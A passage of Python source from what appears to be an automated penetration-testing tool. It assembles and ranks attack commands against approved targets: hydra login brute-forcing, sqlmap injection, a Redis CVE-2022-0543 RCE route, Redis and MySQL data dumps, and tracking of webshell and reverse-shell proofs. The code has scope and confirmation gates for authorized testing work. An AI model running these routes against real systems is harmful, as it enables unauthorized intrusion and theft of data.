        tool == "redis-cli" and "KEYS" in stored.upper()
    ):
        return build_redis_cli_keys(host)
    if vector == "redis_rce" or (
        tool == "redis-cli"
        and (
            "EVAL" in stored.upper()
            or "--eval" in stored.lower()
            or "loadlib" in stored.lower()
            or "0543" in stored.lower()
        )
    ):
        return build_redis_cve_2022_0543(host)
    if vector == "redis_info" or (
        tool in {"nmap", "redis-cli"} and ("redis-info" in stored or "redis-cli" in stored)
    ):
        if "redis-cli" in stored and tool_binary_available("redis-cli"):
            if "KEYS" in stored.upper():
                return build_redis_cli_keys(host)
            if (
                "EVAL" in stored.upper()
                or "--eval" in stored.lower()
                or "loadlib" in stored.lower()
            ):
                return build_redis_cve_2022_0543(host)
            return build_redis_cli_ping(host)
        return build_redis_info_check(host)
    if vector == "version_exploit" or (
        tool == "searchsploit" and re.search(r"(?i)\s-x(?:\s|=|$)", stored)
    ):
        path_m = re.search(r"(?i)-x\s+(\S+)", stored)
        if path_m:
            return build_searchsploit_exploit(path_m.group(1)) or stored
        return stored
    if vector == "version_lookup" or tool == "searchsploit":
        if stored.lower().startswith("searchsploit"):
            return stored
        product = path if path not in {"", "/"} else ""
        return build_searchsploit_query(product) or stored
    if tool == "blazar-probe" or (
        vector in {"xss", "csrf", "ssrf"} and stored.lower().startswith("blazar-probe")
    ):
        kind = "xss"
        if vector == "csrf" or " csrf" in f" {stored.lower()} ":
            kind = "csrf"
        elif vector == "ssrf" or " ssrf" in f" {stored.lower()} ":
            kind = "ssrf"
        elif vector == "xss" or " xss " in f" {stored.lower()} ":
            kind = "xss"
        if stored.lower().startswith("blazar-probe"):
            parts = stored.split()
            if len(parts) >= 2 and parts[1].lower() in {"xss", "csrf", "ssrf"}:
                kind = parts[1].lower()
        url = ""
        url_m = re.search(r"https?://\S+", stored)
        if url_m:
            url = url_m.group(0)
        if not url:
            url = join_target_url(scheme_pref, authority or host, path)
        return build_blazar_probe(kind, url)
    # blazar-attack must win over the nuclei xss/csrf/ssrf catch-all below —
    # otherwise proven Stage 2 recipes rewrite to nuclei on refresh.
    if tool == "blazar-attack" or stored.lower().startswith("blazar-attack"):
        kind = "login"
        if stored.lower().startswith("blazar-attack"):
            parts = stored.split()
            if len(parts) > 1:
                kind = parts[1].lower()
        elif vector == "sqli":
            kind = "sqli"
        elif vector == "cmdi":
            kind = "cmdi"
        elif vector == "standing":
            kind = "standing"
        elif vector in {"upload", "rce"}:
            kind = "upload"
        elif vector == "xss":
            kind = "xss"
        elif vector == "csrf":
            kind = "csrf"
        elif vector == "ssrf":
            kind = "ssrf"
        elif vector == "xxe":
            kind = "xxe"
        elif vector in {"admin_access", "form_auth"}:
            kind = "login"
        # Prefer URL already on the stored command (keeps /vulnerabilities/...).
        url_m = re.search(r"https?://\S+", stored)
        if url_m:
            url = url_m.group(0).rstrip("\"'")
        elif path and path not in {"", "/"} and (
            "/vulnerabilities/" in path or path.endswith(".php")
        ):
            url = join_target_url(scheme_pref, authority or host, path)
        else:
            origin = primary_web_origin(approved_targets) if approved_targets else ""
            url = origin or join_target_url(scheme_pref, authority or host, "/")
        return build_blazar_attack(kind, url)
    if vector in {"path_nuclei", "xss", "csrf", "ssrf", "graphql_probe"} or tool == "nuclei":
        tags_opt = ""
        tags_m = re.search(r"(?:^|\s)-tags\s+(\S+)", stored)
        if tags_m:
            tags_opt = tags_m.group(1)
        elif vector == "xss":
            tags_opt = "xss"
        elif vector == "csrf":
            tags_opt = "csrf"
        elif vector == "ssrf":
            tags_opt = "ssrf"
        elif vector == "graphql_probe":
            tags_opt = "graphql"
        url = join_target_url(scheme_pref, authority or host, path)
        return build_nuclei_scan(url, tags=tags_opt)
    if vector == "sqli" or tool == "sqlmap":
        if stored and stored.lower().startswith("sqlmap"):
            # Refresh cookie from env; keep URL; force --batch.
            url_m2 = re.search(r"https?://\S+", stored, re.I)
            target = url_m2.group(0) if url_m2 else join_target_url(
                scheme_pref, authority or host, path if path != "/" else "/?id=1"
            )
            # Strip trailing flags accidentally glued to URL.
            target = target.split()[0].rstrip('"').rstrip("'")
            return build_sqlmap_scan(target, state)
        url = join_target_url(
            scheme_pref, authority or host, path if path != "/" else "/?id=1"
        )
        return build_sqlmap_scan(url, state)
    return stored


def refresh_open_route_commands(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> int:
    """Refresh stored route argv from builders (wordlist env / -I). Returns count updated."""
    updated = 0
    host_hint = primary_assessment_target(approved_targets or ()) or ""
    for route in list(state.routes):
        status = str(route.get("status", "")).lower()
        if status not in {"open", "attempted", "proven"}:
            continue
        if host_hint and str(route.get("host", "")).strip():
            # Keep foreign hosts, still rebuild their own host.
            pass
        new_cmd = rebuild_route_command(
            route, state=state, approved_targets=approved_targets
        )
        old_cmd = str(route.get("command", "")).strip()
        if not new_cmd or " ".join(new_cmd.split()) == " ".join(old_cmd.split()):
            continue
        upsert_route(
            state,
            host=str(route.get("host", "")),
            path=str(route.get("path", "/")),
            vector=str(route.get("vector", "exploit_signal")),
            tool=str(route.get("tool", "")),
            command=new_cmd,
            status=status,
            confidence=str(route.get("confidence", "medium")),
            evidence_id=str(route.get("evidence_id", "")),
            note=str(route.get("note", "")),
        )
        updated += 1
    return updated


def mark_routes_for_command(
    state: SessionState,
    command: str,
    *,
    status: str,
    evidence_id: str = "",
    note: str = "",
) -> int:
    """Update routes whose recipe matches this command.

    Exact argv match first; for hydra form/basic, also match by host+path+vector so
    proven status sticks when -s/port or wordlist paths differ slightly.
    """
    key = " ".join((command or "").split())
    if not key:
        return 0
    updated = 0
    binary = command_binary(command)
    for route in state.routes:
        rcmd = " ".join(str(route.get("command", "")).split())
        matched = rcmd == key
        if not matched and binary == "hydra":
            vector = str(route.get("vector", "")).lower()
            tool = str(route.get("tool", "")).lower()
            if tool == "hydra" or vector in {"form_auth", "basic_auth", "ssh_auth"}:
                # Same module family + path → update even if -s/wordlists differ.
                if vector == "form_auth" and "http-post-form" in key:
                    matched = True
                elif vector == "basic_auth" and (
                    "http-get" in key or "https-get" in key
                ):
                    matched = True
                elif vector == "ssh_auth" and "ssh://" in key:
                    matched = True
        if not matched and binary == "blazar-attack":
            # Match by module/vector so proven blazar-attack upgrades a stale
            # nuclei/probe recipe on the same XSS/CSRF/SSRF/… route.
            parts = key.split()
            mod = parts[1].lower() if len(parts) > 1 else ""
            vector = str(route.get("vector", "")).lower()
            tool = str(route.get("tool", "")).lower()
            mod_to_vector = {
                "login": "admin_access",
                "auto": "admin_access",
                "sqli": "sqli",
                "cmdi": "cmdi",
                "upload": "upload",
                "xss": "xss",
                "csrf": "csrf",
                "ssrf": "ssrf",
                "xxe": "xxe",
                "standing": "standing",
            }
            want = mod_to_vector.get(mod, "")
            if want and (
                tool == "blazar-attack"
                or vector == want
                or (mod == "login" and vector in {"admin_access", "form_auth"})
            ):
                matched = True
        if not matched:
            continue
        use_cmd = key if binary in {"hydra", "blazar-attack"} else (rcmd or key)
        use_tool = binary if binary == "blazar-attack" else str(route.get("tool", ""))
        upsert_route(
            state,
            host=str(route.get("host", "")),
            path=str(route.get("path", "/")),
            vector=str(route.get("vector", "exploit_signal")),
            tool=use_tool,
            command=use_cmd,
            status=status,
            confidence=str(route.get("confidence", "medium")),
            evidence_id=evidence_id or str(route.get("evidence_id", "")),
            note=note or str(route.get("note", "")),
        )
        updated += 1
    return updated


def sync_routes_from_evidence(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 10,
) -> list[dict[str, Any]]:
    """Harvest CONFIRM-ready routes from Stage 2 evidence / recipes into session.routes."""
    host = primary_assessment_target(approved_targets)
    if not host:
        return list_open_routes(state, limit=limit)
    sync_app_class_and_hypotheses(state, approved_targets=approved_targets)
    refresh_open_route_commands(state, approved_targets=approved_targets)
    tags = _finding_tags(state)
    web_only = operator_web_only_scope(approved_targets)
    redis_focus = operator_redis_focus(approved_targets)
    # 1. Explicit exploit recipes (hydra / nuclei / sqlmap).
    for item in exploit_path_recipes(state, approved_targets=approved_targets, limit=limit):
        tool = str(item.get("tool", "")).strip()
        cmd = str(item.get("command", "")).strip()
        path = str(item.get("path", "")).strip() or "/"
        if not cmd:
            continue
        # Web-only assessments must not harvest Redis Stage 2 recipes.
        if web_only and not redis_focus:
            if (
                str(item.get("vector", "")).lower() == "redis_info"
                or "-tags redis" in cmd.lower()
                or "redis-info" in cmd.lower()
            ):
                continue
        vector = "path_nuclei"
        if tool == "hydra":
            if "ssh://" in cmd.lower():
                vector = "ssh_auth"
            elif "https-get" in cmd or "http-get" in cmd:
                vector = "basic_auth"
            else:
                vector = "form_auth"
        elif tool == "sqlmap":
            vector = "sqli"
        elif tool == "blazar-probe":
            vector = "xss" if " xss " in f" {cmd.lower()} " or cmd.lower().startswith("blazar-probe xss") else "csrf"
        elif tool == "blazar-attack":
            parts = cmd.split()
            mod = parts[1].lower() if len(parts) > 1 else "login"
            vector = {
                "login": "admin_access",
                "auto": "admin_access",
                "sqli": "sqli",
                "cmdi": "cmdi",
                "upload": "upload",
                "xss": "xss",
                "csrf": "csrf",
                "ssrf": "ssrf",
                "xxe": "xxe",
                "standing": "standing",
                "lfi": "lfi",
                "idor": "idor",
                "jwt": "jwt",
                "graphql_exfil": "graphql_exfil",
                "graphql_batch": "graphql_batch",
                "ssti": "ssti",
                "mass_assign": "mass_assign",
                "bypass403": "bypass403",
                "waf_evasion": "waf_evasion",
                "race": "race",
                "cloud_bucket": "cloud_bucket",
                "deserialization": "deserialization",
                "smuggling": "smuggling",
                "cache": "cache",
            }.get(mod, "exploit_signal")
        elif tool == "blazar-surface":
            vector = (
                "source_leak"
                if "source_leak" in cmd.lower()
                else "content_discovery"
            )
        elif tool == "searchsploit":
            vector = "version_lookup"
        elif tool == "nmap" and "ftp-anon" in cmd:
            vector = "ftp_anon"
        elif tool == "nmap" and "redis-info" in cmd:
            vector = "redis_info"
        elif tool == "redis-cli":
            vector = "redis_info"
        explicit = str(item.get("vector", "")).strip().lower()
        if explicit in ROUTE_VECTORS:
            vector = explicit
        upsert_route(
            state,
            host=host,
            path=path,
            vector=vector,
            tool=tool,
            command=cmd,
            status="open",
            confidence="high" if vector in {"basic_auth", "form_auth", "sqli"} else "medium",
            note=str(item.get("note", ""))[:200],
        )
    # 2. Auth catch-all / basic_auth without recipe still seeds a path route.
    if tags & {"basic_auth", "auth_required", "auth_catchall"}:
        scheme, authority = assessment_http_authority(approved_targets, state)
        auth_host, auth_port = _authority_host_port(authority)
        for path in auth_protected_paths(state, approved_targets=approved_targets)[:3]:
            if tool_binary_available("hydra"):
                cmd = build_hydra_http_basic(
                    auth_host or host,
                    path,
                    use_https=scheme == "https" or _prefer_https(state),
                    port=auth_port,
                    state=state,
                )
                upsert_route(
                    state,
                    host=host,
                    path=path,
                    vector="basic_auth",
                    tool="hydra",
                    command=cmd,
                    status="open",
                    confidence="high",
                    note="Basic-auth / 401 realm route",
                )
            else:
                upsert_route(
                    state,
                    host=host,
                    path=path,
                    vector="auth_catchall",
                    tool="",
                    command="",
                    status="open",
                    confidence="medium",
                    note="Auth-protected path (install hydra for Basic recipe)",
                )
    # 3. SSH when port 22 observed — skip on web-only operator URL runs.
    if (
        not web_only
        and "22" in observed_open_port_numbers(state)
        and tool_binary_available("hydra")
    ):
        upsert_route(
            state,
            host=host,
            path="/",
            vector="ssh_auth",
            tool="hydra",
            command=build_hydra_ssh(host),
            status="open",
            confidence="high",
            note="SSH auth route (port 22 observed; CONFIRM)",
        )
    # 3b. FTP anon when port 21 observed (or operator focus includes 21).
    if (
        (not web_only or "21" in scope_focus_ports(approved_targets))
        and ("21" in observed_open_port_numbers(state) or "ftp_service" in tags)
        and tool_binary_available("nmap")
    ):
        upsert_route(
            state,
            host=host,
            path="/",
            vector="ftp_anon",
            tool="nmap",
            command=build_ftp_anon_check(host),
            status="open",
            confidence="medium",
            note="FTP anonymous check (port 21; CONFIRM)",
        )
    # 3b2. Redis — only when Redis is operator focus (or non-web scope).
    if (
        (redis_focus or not web_only)
        and ("6379" in observed_open_port_numbers(state) or "redis_service" in tags)
    ):
        if tool_binary_available("nmap"):
            upsert_route(
                state,
                host=host,
                path="/",
                vector="redis_info",
                tool="nmap",
                command=build_redis_info_check(host),
                status="open",
                confidence="high",
                note="Redis redis-info NSE (port 6379; CONFIRM; not redis-brute)",
            )
        elif tool_binary_available("redis-cli"):
            upsert_route(
                state,
                host=host,
                path="/",
                vector="redis_info",
                tool="redis-cli",
                command=build_redis_cli_ping(host),
                status="open",
                confidence="high",
                note="Redis PING (port 6379; CONFIRM)",
            )
        if tool_binary_available("redis-cli") and (
            "redis_unauth" in tags or "redis_info_done" in tags
        ):
            upsert_route(
                state,
                host=host,
                path="/",
                vector="redis_dump",
                tool="redis-cli",
                command=build_redis_cli_keys(host),
                status="open",
                confidence="high",
                note="Redis KEYS dump (port 6379; CONFIRM; R2)",
            )
            if "redis_rce" not in tags and (
                "redis_cve_2022_0543_candidate" in tags
                or redis_cve_2022_0543_evidenced(state)
            ):
                upsert_route(
                    state,
                    host=host,
                    path="/",
                    vector="redis_rce",
                    tool="redis-cli",
                    command=build_redis_cve_2022_0543(host),
                    status="open",
                    confidence="high",
                    note="Redis CVE-2022-0543 Lua RCE (CONFIRM; use redis-rce)",
                )
    elif web_only and not redis_focus:
        # Drop Redis Stage 2 bleed left from earlier sync / host-wide nmap.
        state.routes = [
            route
            for route in state.routes
            if str(route.get("vector", "")).lower()
            not in {"redis_info", "redis_dump", "redis_rce"}
            and "-tags redis" not in str(route.get("command", "")).lower()
            and "redis-tagged" not in str(route.get("note", "")).lower()
        ]
    # 3b2b. N56 PHP2Shell — CONFIRM nuclei/searchsploit when version window matched.
    if "php2shell_candidate" in tags:
        try:
            from blazar_core.php2shell import php2shell_confirm_recipes as _p2s_recipes

            for recipe in _p2s_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds={
                    " ".join(str(r.get("command", "")).split())
                    for r in (state.routes or [])
                },
                limit=2,
            ):
                upsert_route(
                    state,
                    host=host,
                    path=str(recipe.get("path") or "/"),
                    vector="php2shell",
                    tool=str(recipe.get("tool") or "nuclei"),
                    command=str(recipe.get("command") or ""),
                    status="open",
                    confidence="medium",
                    note=str(
                        recipe.get("note") or "PHP2Shell CONFIRM (version≠Access)"
                    ),
                )
        except Exception:  # noqa: BLE001
            pass
    # 3b2c. N61 DefaultCreds — CONFIRM hydra/login when product fingerprint matched.
    if "default_creds_candidate" in tags or tags & {
        "web_fingerprint",
        "app_class",
        "login_candidate",
    }:
        try:
            from blazar_core.default_creds import (
                default_creds_confirm_recipes as _dc_recipes,
            )

            for recipe in _dc_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds={
                    " ".join(str(r.get("command", "")).split())
                    for r in (state.routes or [])
                },
                limit=2,
                ensure_cap_fn=ensure_hydra_wordlist_cap,
            ):
                upsert_route(
                    state,
                    host=host,
                    path=str(recipe.get("path") or "/"),
                    vector=str(recipe.get("vector") or "default_creds"),
                    tool=str(recipe.get("tool") or "hydra"),
                    command=str(recipe.get("command") or ""),
                    status="open",
                    confidence="medium",
                    note=str(
                        recipe.get("note")
                        or "N61 defaultcreds CONFIRM (defaults≠Access)"
                    ),
                )
        except Exception:  # noqa: BLE001
            pass
    # 3b2d. N63 PeiQi/Goby selective CVE — CONFIRM nuclei/searchsploit.
    if "peiqi_goby_cve_candidate" in tags or tags & {
        "cve_candidate",
        "web_fingerprint",
        "stack_fingerprint",
    }:
        try:
            from blazar_core.peiqi_goby_cve import (
                peiqi_goby_confirm_recipes as _pg_recipes,
            )

            for recipe in _pg_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds={
                    " ".join(str(r.get("command", "")).split())
                    for r in (state.routes or [])
                },
                limit=2,
            ):
                upsert_route(
                    state,
                    host=host,
                    path=str(recipe.get("path") or "/"),
                    vector=str(recipe.get("vector") or "peiqi_goby_cve"),
                    tool=str(recipe.get("tool") or "nuclei"),
                    command=str(recipe.get("command") or ""),
                    status="open",
                    confidence="medium",
                    note=str(
                        recipe.get("note")
                        or "N63 PeiQi/Goby CONFIRM (fingerprint≠Access)"
                    ),
                )
        except Exception:  # noqa: BLE001
            pass
    # 3b2d2. N67 CISA KEV — CONFIRM nuclei kev/cisa + searchsploit deepen.
    if "kev_candidate" in tags or tags & {
        "cve_candidate",
        "web_fingerprint",
        "stack_fingerprint",
        "searchsploit_path",
    }:
        try:
            from blazar_core.kev_feed import kev_confirm_recipes as _kev_recipes

            for recipe in _kev_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds={
                    " ".join(str(r.get("command", "")).split())
                    for r in (state.routes or [])
                },
                limit=3,
                build_searchsploit_exploit_fn=build_searchsploit_exploit,
            ):
                upsert_route(
                    state,
                    host=host,
                    path=str(recipe.get("path") or "/"),
                    vector=str(recipe.get("vector") or "kev_nuclei_tags"),
                    tool=str(recipe.get("tool") or "nuclei"),
                    command=str(recipe.get("command") or ""),
                    status="open",
                    confidence="medium",
                    note=str(
                        recipe.get("note")
                        or "N67 CISA KEV CONFIRM (KEV≠Access)"
                    ),
                )
        except Exception:  # noqa: BLE001
            pass
    # 3b2e. N64 Node/Express/Next cheatsheet — CONFIRM proto/SSRF/deser.
    if "nodejs_stack_candidate" in tags:
        try:
            from blazar_core.nodejs_recipes import (
                nodejs_confirm_recipes as _n64_recipes,
            )

            for recipe in _n64_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds={
                    " ".join(str(r.get("command", "")).split())
                    for r in (state.routes or [])
                },
                limit=2,
                build_blazar_attack_fn=build_blazar_attack,
            ):
                upsert_route(
                    state,
                    host=host,
                    path=str(recipe.get("path") or "/"),
                    vector=str(recipe.get("vector") or "nodejs_stack"),
                    tool=str(recipe.get("tool") or "blazar-attack"),
                    command=str(recipe.get("command") or ""),
                    status="open",
                    confidence="medium",
                    note=str(
                        recipe.get("note")
                        or "N64 Node cheatsheet CONFIRM (fingerprint≠Access)"
                    ),
                )
        except Exception:  # noqa: BLE001
            pass
    # 3b3. MySQL hydra + dump when 3306 observed.
    if (
        not web_only
        and ("3306" in observed_open_port_numbers(state) or "mysql_service" in tags)
    ):
        if tool_binary_available("hydra"):
            upsert_route(
                state,
                host=host,
                path="/",
                vector="mysql_auth",
                tool="hydra",
                command=build_hydra_mysql(host),
                status="open",
                confidence="high",
                note="MySQL hydra (port 3306; CONFIRM; R2)",
            )
        if tool_binary_available("mysqldump"):
            dump_user, dump_pass = "root", ""
            cred_note = _finding_note(state, "mysql_creds") or ""
            cred_m = re.search(r"login=(\S+)\s+password=(\S+)", cred_note)
            if cred_m:
                dump_user, dump_pass = cred_m.group(1), cred_m.group(2)
            upsert_route(
                state,
                host=host,
                path="/",
                vector="mysql_dump",
                tool="mysqldump",
                command=build_mysql_dump(host, user=dump_user, password=dump_pass),
                status="open",
                confidence="medium",
                note="MySQL mysqldump (CONFIRM; R2)",
            )
    # 3c. searchsploit list + optional -x from captured path.
    if tool_binary_available("searchsploit"):
        product = preferred_searchsploit_product(state)
        cmd = build_searchsploit_query(product) if product else ""
        if cmd:
            upsert_route(
                state,
                host=host,
                path=product[:40] or "/",
                vector="version_lookup",
                tool="searchsploit",
                command=cmd,
                status="open",
                confidence="medium",
                note=f"searchsploit list for {product[:80]}",
            )
        sp_path = _finding_note(state, "searchsploit_path") or ""
        xcmd = build_searchsploit_exploit(sp_path) if sp_path else ""
        if xcmd:
            upsert_route(
                state,
                host=host,
                path=sp_path[:40],
                vector="version_exploit",
                tool="searchsploit",
                command=xcmd,
                status="open",
                confidence="medium",
                note=f"searchsploit -x {sp_path} (CONFIRM; R2)",
            )
    # 4. Top content paths as nuclei routes when binary present and path-nuclei
    # gate still open (skip after host nuclei / HV complete — no Stage 3 padding).
    if tool_binary_available("nuclei") and should_propose_path_nuclei(state):
        scheme, authority = assessment_http_authority(approved_targets, state)
        app_cls = infer_app_class(state)
        for path in prioritize_content_paths(
            state, limit=3, approved_targets=approved_targets
        ):
            url = join_target_url(scheme, authority or host, path)
            tags_opt = ""
            low = path.lower()
            # Only attach product tags when app_class matches — /console alone is
            # often Werkzeug/Flask debugger, not WebLogic.
            if app_cls == "weblogic" and "console" in low:
                tags_opt = "weblogic"
            elif "graphql" in low or app_cls == "graphql":
                tags_opt = "graphql"
            upsert_route(
                state,
                host=host,
                path=path,
                vector="path_nuclei",
                tool="nuclei",
                command=build_nuclei_scan(url, tags=tags_opt),
                status="open",
                confidence="medium",
                note=f"Path probe route for {path}",
            )
    # 5. Promote to proven using *matching* access_proof notes only.
    # Never promote sqlmap/nuclei just because hydra recorded access_proof.
    # Never overwrite every blazar-attack route with the latest global proof note.
    if "access_proof" in tags:
        proofs = [
            str(item.get("note", "")).strip()
            for item in state.findings
            if str(item.get("tag", "")).lower() == "access_proof"
            and str(item.get("note", "")).strip()
        ]
        for route in list(state.routes):
            if str(route.get("status", "")).lower() not in {"open", "attempted", "proven"}:
                continue
            tool = str(route.get("tool", "")).lower()
            vector = str(route.get("vector", "")).lower()
            matched_note = ""
            for proof_note in proofs:
                proof_low = proof_note.lower()
                matches = False
                if tool == "hydra" or vector in {"form_auth", "basic_auth", "ssh_auth"}:
                    matches = (
                        "hydra" in proof_low
                        or "credential success" in proof_low
                        or "form/basic auth" in proof_low
                        or "admin access" in proof_low
                    )
                elif tool == "sqlmap" or vector == "sqli":
                    matches = (
                        "sqlmap" in proof_low
                        or "injectable" in proof_low
                        or "sqli" in proof_low
                    )
                elif vector in {"webshell", "upload"}:
                    matches = "webshell" in proof_low or (
                        vector == "upload" and "upload" in proof_low
                    )
                elif vector == "cmdi":
                    matches = (
                        "cmdi" in proof_low
                        or "command injection" in proof_low
                        or (
                            "rce" in proof_low
                            and "webshell" not in proof_low
                            and "standing" not in proof_low
                        )
                    )
                elif vector == "lfi":
                    matches = "lfi" in proof_low or "file read" in proof_low
                elif vector == "standing":
                    matches = "standing" in proof_low or "reverse shell" in proof_low
                elif vector == "admin_access":
                    matches = (
                        "admin access" in proof_low
                        or "authenticated session" in proof_low
                        or ("login" in proof_low and "webshell" not in proof_low)
                    )
                elif tool == "blazar-attack" or vector in {
                    "rce",
                    "xss",
                    "csrf",
                    "ssrf",
                    "xxe",
                }:
                    matches = (
                        (vector == "xss" and "xss" in proof_low)
                        or (vector == "csrf" and "csrf" in proof_low)
                        or (vector == "ssrf" and "ssrf" in proof_low)
                        or (vector == "xxe" and "xxe" in proof_low)
                        or (vector == "rce" and "rce" in proof_low)
                    )
                elif tool == "blazar-probe" or vector in {"xss", "csrf", "ssrf"}:
                    matches = (
                        ("xss" in proof_low and vector == "xss")
                        or ("csrf" in proof_low and vector == "csrf")
                        or ("ssrf" in proof_low and vector == "ssrf")
                    )
                elif tool == "nuclei" or vector in {
                    "path_nuclei",
                    "graphql_probe",
                }:
                    matches = "nuclei" in proof_low
                if matches:
                    matched_note = proof_note
                    break
            if not matched_note:
                continue
            existing_note = str(route.get("note", "") or "").strip()
            upsert_route(
                state,
                host=str(route.get("host", host)),
                path=str(route.get("path", "/")),
                vector=str(route.get("vector", "exploit_signal")),
                tool=tool,
                command=str(route.get("command", "")),
                status="proven",
                confidence="high",
                note=existing_note or matched_note or "access_proof recorded",
            )
    # 6. Seed proven impact findings as Stage-3 routes (webshell / CMDi / LFI)
    # when operators stamped access outside blazar-attack recipes (Natas-class).
    for tag, vector, default_note in (
        ("webshell_path", "webshell", "Webshell path proven"),
        ("webshell_rce", "webshell", "Webshell RCE proven"),
        ("cmdi_rce", "cmdi", "Command injection RCE proven"),
        ("lfi_proven", "lfi", "LFI / file read proven"),
        ("rce_proof", "rce", "RCE proof recorded"),
    ):
        if tag not in tags:
            continue
        note = _finding_note(state, tag) or default_note
        path = "/"
        url_m = re.search(r"https?://[^\s\"']+", note)
        if url_m:
            try:
                path = urlparse(url_m.group(0)).path or "/"
            except Exception:  # noqa: BLE001
                path = "/"
        elif "path" in note.lower():
            path_m = re.search(r"(/[\w./-]+\.php)", note, re.I)
            if path_m:
                path = path_m.group(1)
        route_host = host
        host_m = re.search(
            r"(?i)\b(natas\d+\.natas\.labs\.overthewire\.org)\b", note
        )
        if host_m:
            route_host = host_m.group(1)
        upsert_route(
            state,
            host=route_host,
            path=path,
            vector=vector,
            tool="stamp",
            command="",
            status="proven",
            confidence="high",
            note=note[:200],
        )
    return list_open_routes(state, limit=limit)


def append_routes_to_memory(
    routes: Sequence[Mapping[str, Any]],
    *,
    memory_path: Path | None = None,
) -> int:
    """Append Stage 3 route cards to memory.jsonl (behavioral memory; no secrets)."""
    from datetime import datetime, timezone

    path = Path(memory_path) if memory_path is not None else MEMORY_PATH
    rows = [dict(item) for item in routes if item]
    if not rows:
        return 0
    path.parent.mkdir(parents=True, exist_ok=True)
    written = 0
    with path.open("a", encoding="utf-8") as handle:
        for route in rows:
            cmd = " ".join(redact_secrets(str(route.get("command", ""))).split())
            note = " ".join(redact_secrets(str(route.get("note", ""))).split())[:240]
            handle.write(
                json.dumps(
                    {
                        "created_at": datetime.now(timezone.utc).isoformat(),
                        "kind": "route_card",
                        "host": str(route.get("host", "")),
                        "path": str(route.get("path", "")),
                        "vector": str(route.get("vector", "")),
                        "tool": str(route.get("tool", "")),
                        "command": cmd,
                        "status": str(route.get("status", "open")),
                        "confidence": str(route.get("confidence", "medium")),
                        "note": note,
                        "route_id": str(route.get("id", "")),
                    },
                    ensure_ascii=False,
                )
                + "\n"
            )
            written += 1
    return written


def is_routes_list_request(text: str) -> bool:
    """Operator asked to list Stage 3 open routes."""
    lowered = " ".join((text or "").strip().lower().split())
    return lowered in {
        "routes",
        "list routes",
        "show routes",
        "open routes",
        "route cards",
        "list route cards",
    }


def parse_route_retry_index(text: str) -> int | None:
    """Parse `retry route N` / `retry N` → 1-based index, or None."""
    lowered = " ".join((text or "").strip().lower().split())
    match = re.match(r"^(?:retry\s+route|retry|route)\s+(\d+)$", lowered)
    if not match:
        return None
    try:
        value = int(match.group(1))
    except ValueError:
        return None
    return value if value >= 1 else None


def _parse_nuclei_hits(output: str) -> list[str]:
    """Extract non-empty nuclei finding lines (silent mode still prints matches)."""
    hits: list[str] = []
    seen: set[str] = set()
    for raw in (output or "").splitlines():
        line = _strip_ansi(raw).strip()
        if not line or line.startswith("["):
            # Skip progress / info banners like [INF], [WRN]
            if re.match(r"^\[(?:INF|WRN|ERR|DBG|FTL)\]", line, re.IGNORECASE):
                continue
        compact = " ".join(line.split())
        if len(compact) < 8:
            continue
        # Typical: [critical][http] template-id http://host
        # Modern:  [CVE-2020-2551] [http] [critical] https://host/...
        if not (
            re.match(r"^\[(?:critical|high|medium|low|info)\]", compact, re.IGNORECASE)
            or re.search(
                r"\[(?:critical|high|medium|low|info)\]", compact, re.IGNORECASE
            )
            or "://" in compact
        ):
            continue
        key = compact.lower()[:160]
        if key in seen:
            continue
        seen.add(key)
        hits.append(compact[:220])
        if len(hits) >= 20:
            break
    return hits


# Nuclei templates that commonly match product/version strings only (not RCE oracles).
# ShadowLogic: CVE-2020-2551 hit LoginForm.jsp via version fingerprint — not IIOP RCE.
_NUCLEI_FINGERPRINT_ONLY_CVES = frozenset(
    {
        "cve-2020-2551",
    }
)
_NUCLEI_FINGERPRINT_PATH_TOKENS = (
    "detect",
    "version",
    "fingerprint",
    "tech-detect",
    "exposed-panel",
    "panel-detect",
    "weblogic-version",
)
_NUCLEI_EXPLOIT_PATH_MARKERS = (
    "%252e",
    "%2e%2e",
    "console.portal",
    "ws_utc",
    "keystore",
    "_async",
    "wls-wsat",
    "bea_wls",
    "uddiexplorer",
)


def _nuclei_hit_severity(line: str) -> str | None:
    """Return nuclei severity token when present anywhere in the hit line."""
    match = re.search(
        r"\[(critical|high|medium|low|info)\]", line or "", re.IGNORECASE
    )
    return match.group(1).lower() if match else None


def _nuclei_hit_is_fingerprint(line: str) -> bool:
    """True when a nuclei hit is a version/fingerprint/detect match, not RCE proof.

    Severity alone never proves RCE. CVE-2020-2551 on LoginForm.jsp is the
    ShadowLogic false-positive: template critical ≠ confirmed IIOP RCE.
    """
    low = (line or "").lower()
    if not low:
        return False
    if any(cve in low for cve in _NUCLEI_FINGERPRINT_ONLY_CVES):
        return True
    # Template id / path tokens that indicate detection-only matchers.
    if any(
        re.search(rf"(?i)(?:^|[\s\[/_\-.]){re.escape(tok)}(?:[\s\]/_\-.]|$)", low)
        for tok in _NUCLEI_FINGERPRINT_PATH_TOKENS
    ):
        return True
    # Console login page without exploit-path markers → version/panel fingerprint.
    login_surface = "loginform.jsp" in low or "/console/login" in low
    if login_surface and not any(m in low for m in _NUCLEI_EXPLOIT_PATH_MARKERS):
        return True
    return False


def _nuclei_output_has_rce_oracle(output: str) -> bool:
    """True when nuclei stdout shows an execution oracle (not mere template match)."""
    return bool(_nuclei_rce_oracle_snippet(output))


def _nuclei_rce_oracle_snippet(output: str) -> str:
    """Extract a short RCE-oracle fragment from nuclei stdout (for U1 stamp notes).

    Fingerprint/template lines alone return empty — callers must not mint Access
    without this snippet (or an equivalent oracle in the stamp note).
    """
    text = _strip_ansi(output or "")
    if not text:
        return ""
    # Prefer hard execution evidence (uid=/gid=/whoami) over OAST wording.
    m = re.search(r"(?i)\buid=\d+[^\n]{0,80}", text)
    if m:
        return " ".join(m.group(0).split())[:120]
    m = re.search(r"(?i)\bgid=\d+[^\n]{0,80}", text)
    if m:
        return " ".join(m.group(0).split())[:120]
    m = re.search(
        r"(?i)\bwhoami\b.{0,40}\b(?:oracle|root|www-data|weblogic)\b[^\n]{0,40}",
        text,
    )
    if m:
        return " ".join(m.group(0).split())[:120]
